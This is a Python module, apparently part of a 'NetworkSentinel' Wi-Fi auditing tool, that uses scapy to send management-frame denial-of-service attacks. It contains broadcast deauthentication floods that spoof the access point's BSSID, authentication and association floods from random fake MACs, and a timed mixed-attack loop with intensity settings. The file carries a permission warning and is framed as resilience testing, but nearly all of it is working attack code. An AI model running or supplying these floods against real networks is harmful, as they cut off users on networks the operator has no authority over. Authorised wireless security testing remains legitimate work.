"""
NetworkSentinel - Management Frame Stress-Tester
Deauthentication and Authentication DoS simulations for WPA2/WPA3 resilience testing
"""

import threading
import time
import random
from typing import Dict, List, Optional, Callable
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum

from scapy.all import (
    RadioTap, Dot11, Dot11Beacon, Dot11Deauth, Dot11Auth, 
    Dot11AssoReq, Dot11AssoResp, sendp, sniff, conf, Ether
)

from ..core.logger import get_logger


class AttackType(Enum):
    """Types of management frame attacks to simulate"""
    DEAUTH_FLOOD = "deauth_flood"
    AUTH_FLOOD = "auth_flood"
    ASSOC_FLOOD = "assoc_flood"
    BEACON_FLOOD = "beacon_flood"
    PROBE_FLOOD = "probe_flood"
    MIXED = "mixed"


@dataclass
class StressTestResult:
    """Results from a stress test"""
    attack_type: AttackType
    target_bssid: str
    target_ssid: str
    packets_sent: int
    duration: float
    success: bool
    target_responded: bool
    clients_affected: int
    recovery_time: Optional[float] = None
    notes: str = ""


class StressTester:
    """
    Management Frame Stress-Tester
    Simulates various DoS attacks against Wi-Fi networks for security auditing
    
    WARNING: Use only on networks you own or have explicit permission to test
    """
    
    # Common SSIDs for beacon flood
    FAKE_SSIDS = [
        "Free Public Wi-Fi", "FBI Surveillance Van", "Malware Distribution",
        "Virus Infected", "Hackers Only", "5G Radiation", "Alien Signal",
        "Skynet Global", "Illuminati Guest", "Area 51 WiFi",
        "Top Secret", "Classified Network", "Government Surveillance",
        "CIA Safe House", "NSA Listening Post", "DEADBEEF",
        "C:\\Virus.exe", "pwned", "404 Network Not Found",
        "Loading...", "Connection Failed", "Authentication Required",
    ]
    
    def __init__(self, interface: Optional[str] = None):
        """
        Initialize stress tester
        
        Args:
            interface: Wi-Fi interface to use
        """
        self.interface = interface
        self.logger = get_logger()
        self.is_testing: bool = False
        self._stop_event = threading.Event()
        self._test_thread: Optional[threading.Thread] = None
        self._callbacks: List[Callable] = []
        self.results: List[StressTestResult] = []
        
        # Statistics
        self.packets_sent: int = 0
        self.test_start_time: Optional[datetime] = None
        
        # Initialize interface
        self._init_interface()
    
    def _init_interface(self):
        """Initialize Wi-Fi interface"""
        try:
            if self.interface:
                conf.iface = self.interface
            else:
                self.interface = conf.iface
        except Exception as e:
            self.logger.error(f"Failed to initialize interface: {e}")
    
    def start_deauth_test(self, target_bssid: str, target_mac: Optional[str] = None,
                         count: int = 10, interval: float = 0.1,
                         broadcast: bool = True) -> bool:
        """
        Start deauthentication flood test
        
        Args:
            target_bssid: Target access point BSSID
            target_mac: Specific client MAC (None for broadcast)
            count: Number of deauth frames to send
            interval: Interval between frames in seconds
            broadcast: Use broadcast address
            
        Returns:
            True if test started
        """
        if self.is_testing:
            return False
        
        self.is_testing = True
        self._stop_event.clear()
        self.packets_sent = 0
        self.test_start_time = datetime.now()
        
        self._test_thread = threading.Thread(
            target=self._deauth_loop,
            args=(target_bssid, target_mac, count, interval, broadcast)
        )
        self._test_thread.start()
        
        self.logger.info(f"Starting deauth test on {target_bssid}")
        return True
    
    def _deauth_loop(self, target_bssid: str, target_mac: Optional[str],
                    count: int, interval: float, broadcast: bool):
        """Deauth test loop"""
        try:
            # Build deauth packet
            if broadcast or not target_mac:
                dst_mac = "ff:ff:ff:ff:ff:ff"
            else:
                dst_mac = target_mac
            
            dot11 = Dot11(
                type=0, subtype=12,
                addr1=dst_mac,
                addr2=target_bssid,
                addr3=target_bssid
            )
            packet = RadioTap()/dot11/Dot11Deauth(reason=7)
            
            for i in range(count):
                if self._stop_event.is_set():
                    break
                
                sendp(packet, iface=self.interface, verbose=False)
                self.packets_sent += 1
                time.sleep(interval)
            
            # Calculate results
            duration = (datetime.now() - self.test_start_time).total_seconds()
            result = StressTestResult(
                attack_type=AttackType.DEAUTH_FLOOD,
                target_bssid=target_bssid,
                target_ssid="",
                packets_sent=self.packets_sent,
                duration=duration,
                success=True,
                target_responded=False,
                clients_affected=0,
                notes=f"Sent {self.packets_sent} deauth frames in {duration:.2f}s"
            )
            self.results.append(result)
            self._notify_callbacks('test_complete', result)
            
        except Exception as e:
            self.logger.error(f"Deauth test error: {e}")
        finally:
            self.is_testing = False
    
    def start_auth_flood_test(self, target_bssid: str, count: int = 100,
                             interval: float = 0.01) -> bool:
        """
        Start authentication flood test
        
        Args:
            target_bssid: Target access point BSSID
            count: Number of auth frames to send
            interval: Interval between frames
            
        Returns:
            True if test started
        """
        if self.is_testing:
            return False
        
        self.is_testing = True
        self._stop_event.clear()
        self.packets_sent = 0
        self.test_start_time = datetime.now()
        
        self._test_thread = threading.Thread(
            target=self._auth_flood_loop,
            args=(target_bssid, count, interval)
        )
        self._test_thread.start()
        
        self.logger.info(f"Starting auth flood test on {target_bssid}")
        return True
    
    def _auth_flood_loop(self, target_bssid: str, count: int, interval: float):
        """Auth flood test loop"""
        try:
            for i in range(count):
                if self._stop_event.is_set():
                    break
                
                # Generate random MAC
                fake_mac = self._random_mac()
                
                # Build auth packet
                dot11 = Dot11(
                    type=0, subtype=11,
                    addr1=target_bssid,
                    addr2=fake_mac,
                    addr3=target_bssid
                )
                packet = RadioTap()/dot11/Dot11Auth(
                    seqnum=0,
                    subtype=11,
                    reason=0,
                    status=0
                )
                
                sendp(packet, iface=self.interface, verbose=False)
                self.packets_sent += 1
                
                if interval > 0:
                    time.sleep(interval)
            
            duration = (datetime.now() - self.test_start_time).total_seconds()
            result = StressTestResult(
                attack_type=AttackType.AUTH_FLOOD,
                target_bssid=target_bssid,
                target_ssid="",
                packets_sent=self.packets_sent,
                duration=duration,
                success=True,
                target_responded=False,
                clients_affected=0,
                notes=f"Sent {self.packets_sent} auth frames in {duration:.2f}s"
            )
            self.results.append(result)
            self._notify_callbacks('test_complete', result)
            
        except Exception as e:
            self.logger.error(f"Auth flood test error: {e}")
        finally:
            self.is_testing = False
    
    def start_assoc_flood_test(self, target_bssid: str, count: int = 100,
                              interval: float = 0.01) -> bool:
        """
        Start association flood test
        
        Args:
            target_bssid: Target access point BSSID
            count: Number of assoc frames to send
            interval: Interval between frames
            
        Returns:
            True if test started
        """
        if self.is_testing:
            return False
        
        self.is_testing = True
        self._stop_event.clear()
        self.packets_sent = 0
        self.test_start_time = datetime.now()
        
        self._test_thread = threading.Thread(
            target=self._assoc_flood_loop,
            args=(target_bssid, count, interval)
        )
        self._test_thread.start()
        
        self.logger.info(f"Starting assoc flood test on {target_bssid}")
        return True
    
    def _assoc_flood_loop(self, target_bssid: str, count: int, interval: float):
        """Assoc flood test loop"""
        try:
            for i in range(count):
                if self._stop_event.is_set():
                    break
                
                fake_mac = self._random_mac()
                
                dot11 = Dot11(
                    type=0, subtype=0,
                    addr1=target_bssid,
                    addr2=fake_mac,
                    addr3=target_bssid
                )
                packet = RadioTap()/dot11/Dot11AssoReq(
                    cap=0x1100,
                    listen_interval=0
                )
                
                sendp(packet, iface=self.interface, verbose=False)
                self.packets_sent += 1
                
                if interval > 0:
                    time.sleep(interval)
            
            duration = (datetime.now() - self.test_start_time).total_seconds()
            result = StressTestResult(
                attack_type=AttackType.ASSOC_FLOOD,
                target_bssid=target_bssid,
                target_ssid="",
                packets_sent=self.packets_sent,
                duration=duration,
                success=True,
                target_responded=False,
                clients_affected=0,
                notes=f"Sent {self.packets_sent} assoc frames in {duration:.2f}s"
            )
            self.results.append(result)
            self._notify_callbacks('test_complete', result)
            
        except Exception as e:
            self.logger.error(f"Assoc flood test error: {e}")
        finally:
            self.is_testing = False
    
    def start_mixed_attack(self, target_bssid: str, duration: int = 30,
                          intensity: str = "medium") -> bool:
        """
        Start mixed attack simulation (combination of all attacks)
        
        Args:
            target_bssid: Target BSSID
            duration: Test duration in seconds
            intensity: Attack intensity (low, medium, high)
            
        Returns:
            True if test started
        """
        if self.is_testing:
            return False
        
        self.is_testing = True
        self._stop_event.clear()
        self.packets_sent = 0
        self.test_start_time = datetime.now()
        
        intensity_params = {
            "low": {"delay": 0.5, "count": 5},
            "medium": {"delay": 0.1, "count": 20},
            "high": {"delay": 0.01, "count": 100}
        }
        params = intensity_params.get(intensity, intensity_params["medium"])
        
        self._test_thread = threading.Thread(
            target=self._mixed_attack_loop,
            args=(target_bssid, duration, params)
        )
        self._test_thread.start()
        
        self.logger.info(f"Starting mixed attack test on {target_bssid}")
        return True
    
    def _mixed_attack_loop(self, target_bssid: str, duration: int,
                          params: dict):
        """Mixed attack loop"""
        try:
            start_time = time.time()
            attack_types = [
                self._send_deauth,
                self._send_auth,
                self._send_assoc,
            ]
            
            while not self._stop_event.is_set():
                if time.time() - start_time > duration:
                    break
                
                # Randomly select attack type
                attack_func = random.choice(attack_types)
                attack_func(target_bssid)
                time.sleep(params["delay"])
            
            elapsed = time.time() - start_time
            result = StressTestResult(
                attack_type=AttackType.MIXED,
                target_bssid=target_bssid,
                target_ssid="",
                packets_sent=self.packets_sent,
                duration=elapsed,
                success=True,
                target_responded=False,
                clients_affected=0,
                notes=f"Mixed attack for {elapsed:.2f}s, {self.packets_sent} packets"
            )
            self.results.append(result)
            self._notify_callbacks('test_complete', result)
            
        except Exception as e:
            self.logger.error(f"Mixed attack test error: {e}")
        finally:
            self.is_testing = False
    
    def _send_deauth(self, target_bssid: str):
        """Send deauth frame"""
        dot11 = Dot11(
            type=0, subtype=12,
            addr1="ff:ff:ff:ff:ff:ff",
            addr2=target_bssid,
            addr3=target_bssid
        )
        packet = RadioTap()/dot11/Dot11Deauth(reason=7)
        sendp(packet, iface=self.interface, verbose=False)
        self.packets_sent += 1
    
    def _send_auth(self, target_bssid: str):
        """Send auth frame"""
        fake_mac = self._random_mac()
        dot11 = Dot11(
            type=0, subtype=11,
            addr1=target_bssid,
            addr2=fake_mac,
            addr3=target_bssid
        )
        packet = RadioTap()/dot11/Dot11Auth()
        sendp(packet, iface=self.interface, verbose=False)
        self.packets_sent += 1
    
    def _send_assoc(self, target_bssid: str):
        """Send assoc frame"""
        fake_mac = self._random_mac()
        dot11 = Dot11(
            type=0, subtype=0,
            addr1=target_bssid,
            addr2=fake_mac,
            addr3=target_bssid
        )
        packet = RadioTap()/dot11/Dot11AssoReq(cap=0x1100, listen_interval=0)
        sendp(packet, iface=self.interface, verbose=False)
        self.packets_sent += 1
    
    def stop_test(self):
        """Stop current test"""
        self._stop_event.set()
        self.is_testing = False
        if self._test_thread:
            self._test_thread.join(timeout=5)
        self.logger.info("Stopped stress test")
    
    def _random_mac(self) -> str:
        """Generate random MAC address"""
        # Locally administered unicast MAC
        mac = [0x02, 0x00, 0x00] + [random.randint(0x00, 0xff) for _ in range(3)]
        return ":".join(f"{b:02x}" for b in mac)
    
    def add_callback(self, callback: Callable):
        """Add callback for test events"""
        self._callbacks.append(callback)
    
    def remove_callback(self, callback: Callable):
        """Remove callback"""
        if callback in self._callbacks:
            self._callbacks.remove(callback)
    
    def _notify_callbacks(self, event: str, data):
        """Notify callbacks"""
        for callback in self._callbacks:
            try:
                callback(event, data)
            except Exception as e:
                self.logger.error(f"Callback error: {e}")
    
    def get_statistics(self) -> dict:
        """Get test statistics"""
        return {
            "is_testing": self.is_testing,
            "total_tests": len(self.results),
            "total_packets_sent": sum(r.packets_sent for r in self.results),
            "attack_types": {
                attack_type.name: len([r for r in self.results 
                                      if r.attack_type == attack_type])
                for attack_type in AttackType
            },
            "recent_results": [
                {
                    "type": r.attack_type.name,
                    "target": r.target_bssid,
                    "packets": r.packets_sent,
                    "duration": r.duration,
                }
                for r in self.results[-5:]
            ]
        }
    
    def export_results(self, format: str = 'json') -> str:
        """Export test results"""
        import json
        import csv
        import io
        
        if format == 'json':
            return json.dumps([
                {
                    'attack_type': r.attack_type.name,
                    'target_bssid': r.target_bssid,
                    'target_ssid': r.target_ssid,
                    'packets_sent': r.packets_sent,
                    'duration': r.duration,
                    'success': r.success,
                    'notes': r.notes,
                }
                for r in self.results
            ], indent=2)
        
        elif format == 'csv':
            output = io.StringIO()
            writer = csv.writer(output)
            writer.writerow(['Attack Type', 'Target BSSID', 'SSID', 
                           'Packets Sent', 'Duration', 'Success', 'Notes'])
            for r in self.results:
                writer.writerow([r.attack_type.name, r.target_bssid,
                               r.target_ssid, r.packets_sent, r.duration,
                               r.success, r.notes])
            return output.getvalue()
        
        else:  # text
            lines = []
            lines.append("Stress Test Results")
            lines.append("=" * 60)
            for r in self.results:
                lines.append(f"Type: {r.attack_type.name}")
                lines.append(f"Target: {r.target_bssid}")
                lines.append(f"Packets: {r.packets_sent}, Duration: {r.duration:.2f}s")
                lines.append(f"Notes: {r.notes}")
                lines.append("-" * 40)
            return '\n'.join(lines)